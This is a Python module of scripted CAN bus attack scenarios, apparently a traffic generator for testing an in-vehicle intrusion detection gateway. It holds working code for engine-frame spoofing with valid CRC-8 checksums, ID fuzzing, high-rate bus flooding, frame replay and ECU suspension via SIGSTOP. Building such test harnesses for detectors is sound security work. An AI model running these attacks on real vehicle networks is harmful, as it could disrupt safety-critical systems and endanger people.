"""Five scripted CAN bus attack scenarios shared by --mode pi and --mode udp."""

from __future__ import annotations

import os
import random
import signal
import struct
import time
from pathlib import Path
from typing import Protocol

from gateway.detectors.crc8 import crc8_j1850

VALID_DBC_IDS = (0x0C0, 0x1A0, 0x1B0, 0x3E0)
DLC_BY_ID = {0x0C0: 8, 0x1A0: 4, 0x1B0: 4, 0x3E0: 3}
SCENARIO_CHOICES = ("spoof", "fuzz", "flood", "replay", "suspension")


class AttackTransport(Protocol):
    """Abstract transport used by attack scenarios (Pi SocketCAN or laptop UDP)."""

    def send_frame(self, can_id: int, dlc: int, is_extended: bool, data: bytes) -> None: ...

    def capture_frames(self, can_id: int, count: int, timeout_s: float = 3.0) -> list[tuple[int, bytes]]: ...

    def start_attack(self, scenario: str, target_ecu: str, target_can_id: str) -> None: ...

    def end_attack(self, scenario: str, target_ecu: str, target_can_id: str) -> None: ...


def read_ecu_pid(pid_file: Path, ecu_name: str) -> int:
    """Resolve ECU PID from logs/ecus.pids (key=pid format)."""
    if not pid_file.exists():
        raise FileNotFoundError(f"ECU PID file not found: {pid_file}")
    for line in pid_file.read_text(encoding="utf-8").splitlines():
        if "=" in line:
            name, pid_s = line.strip().split("=", 1)
            if name == ecu_name:
                return int(pid_s)
    raise KeyError(f"ECU '{ecu_name}' not found in {pid_file}")


def signal_ecu(pid_file: Path, ecu_name: str, sig: int) -> None:
    """Send POSIX signal (SIGSTOP/SIGCONT) to a running ECU on the Pi."""
    pid = read_ecu_pid(pid_file, ecu_name)
    os.kill(pid, sig)


def build_spoof_engine_frame(rpm: int = 7500, coolant_c: int = 80, alive: int = 0) -> bytes:
    """Pack forged 0x0C0 EngineData frame with valid CRC-8 SAE J1850."""
    raw = bytearray(struct.pack("<HB3xBB", rpm & 0xFFFF, (coolant_c + 40) & 0xFF, alive & 0x0F, 0))
    raw[-1] = crc8_j1850(bytes(raw[:-1]))
    return bytes(raw)


def _sleep_until(target_mono_s: float) -> None:
    remaining = target_mono_s - time.monotonic()
    if remaining > 0:
        time.sleep(remaining)


def run_scenario(
    scenario: str,
    transport: AttackTransport,
    duration_s: float,
    attack_start_s: float,
    attack_end_s: float,
    target_ecu: str = "engine_ecu",
    target_can_id: int = 0x0C0,
    seed: int = 42,
) -> int:
    """Execute one scenario timeline [0, duration_s] with attack in [attack_start_s, attack_end_s]."""
    if scenario not in SCENARIO_CHOICES:
        raise ValueError(f"Unsupported scenario: {scenario}")

    rng = random.Random(seed)
    t0 = time.monotonic()
    t_start = t0 + attack_start_s
    t_end = t0 + attack_end_s
    t_done = t0 + duration_s

    captured: list[tuple[int, bytes]] = []
    if scenario == "replay":
        # Capture ~20 frames at least 2 s before attack_start so replay jumps against live state
        pre_capture_s = max(0.5, attack_start_s - 3.0)
        _sleep_until(t0 + pre_capture_s)
        captured = transport.capture_frames(target_can_id, count=20, timeout_s=2.5)
        if not captured:
            # Fallback forged valid-CRC frame if bus capture returned empty
            captured = [(8, build_spoof_engine_frame(rpm=1200, coolant_c=80, alive=1))]

    _sleep_until(t_start)
    target_hex = f"0x{target_can_id:03X}"
    transport.start_attack(scenario, target_ecu, target_hex)

    frames_sent = 0
    try:
        if scenario == "spoof":
            while time.monotonic() < t_end:
                payload = build_spoof_engine_frame(rpm=7500, coolant_c=80, alive=0)
                transport.send_frame(0x0C0, 8, False, payload)
                frames_sent += 1
                time.sleep(0.05)  # 20 Hz interleaved spoof

        elif scenario == "fuzz":
            unknown_pool = [cid for cid in range(0x100, 0x7FF) if cid not in VALID_DBC_IDS]
            step = 0
            while time.monotonic() < t_end:
                if step % 2 == 0:
                    cid = rng.choice(unknown_pool)
                    dlc = 8
                else:
                    cid = rng.choice(VALID_DBC_IDS)
                    dlc = DLC_BY_ID[cid]
                payload = bytes(rng.getrandbits(8) for _ in range(dlc))
                transport.send_frame(cid, dlc, False, payload)
                frames_sent += 1
                step += 1
                time.sleep(0.033)  # ~30 fps

        elif scenario == "flood":
            payload = bytes(8)
            next_slot = time.monotonic()
            period_s = 0.0007  # ~1,400 fps (> 1,000 fps, >= 100 frames / 100 ms)
            while time.monotonic() < t_end:
                transport.send_frame(0x000, 8, False, payload)
                frames_sent += 1
                next_slot += period_s
                now = time.monotonic()
                if next_slot > now:
                    time.sleep(next_slot - now)
                elif now - next_slot > 0.05:
                    next_slot = now

        elif scenario == "replay":
            idx = 0
            while time.monotonic() < t_end:
                dlc, payload = captured[idx % len(captured)]
                transport.send_frame(target_can_id, dlc, False, payload)
                frames_sent += 1
                idx += 1
                time.sleep(0.05)

        elif scenario == "suspension":
            _sleep_until(t_end)
    finally:
        transport.end_attack(scenario, target_ecu, target_hex)

    _sleep_until(t_done)
    return frames_sent
